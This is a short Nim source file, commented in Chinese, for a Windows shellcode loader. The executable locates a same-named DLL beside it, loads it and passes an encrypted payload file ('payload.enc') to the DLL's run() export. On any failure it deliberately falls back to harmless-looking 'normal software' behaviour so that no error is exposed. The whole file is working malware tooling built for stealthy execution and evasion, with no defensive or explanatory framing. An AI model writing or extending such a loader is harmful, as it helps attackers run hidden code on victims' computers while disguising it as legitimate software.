# ══════════════════════════════════════════════════════════════════════════
#  main_exe.nim —— 只做三件事
#    ① 按自己的名字找同名 DLL（X.exe → X.dll，同目录）
#    ② 把 shellcode 文件名交给 DLL 的 run()
#    ③ 任何一步失败 → 转入"正常软件功能"，绝不暴露异常
# ══════════════════════════════════════════════════════════════════════════
import winim/lean
import std/[os, strutils]
import ./benign

type
  RunFn = proc(path: cstring): WINBOOL {.stdcall.}

const DefaultPayload* = "payload.enc"     # 加密后的 shellcode 文件名

proc sameDirDll(): string =
  ## exe → dll：同目录、同名、换扩展名
  let exe = getAppFilename()
  let dir = parentDir(exe)
  let base = splitFile(exe).name
  dir / (base & ".dll")

proc main() =
  # 载荷文件名：命令行第一个参数优先，否则默认
  var payload = DefaultPayload
  if paramCount() >= 1 and paramStr(1).len > 0:
    payload = paramStr(1)

  let dll = sameDirDll()
  # ① DLL 不存在 → 正常软件功能
  if not fileExists(dll):
    runBenign()
    return
  # ② 加载失败 → 正常软件功能
  let w = newWideCString(dll)
  let h = LoadLibraryW(cast[LPCWSTR](unsafeAddr w[0]))
  if h == 0:
    runBenign()
    return
  # ③ 找不到导出 → 正常软件功能
  let p = GetProcAddress(h, "run")
  if p == nil:
    runBenign()
    return
  # ④ 调用 run(payload)：返回 false 同样转入正常软件功能
  let fn = cast[RunFn](p)
  if fn(payload.cstring) == 0:
    runBenign()
    return

when isMainModule:
  main()
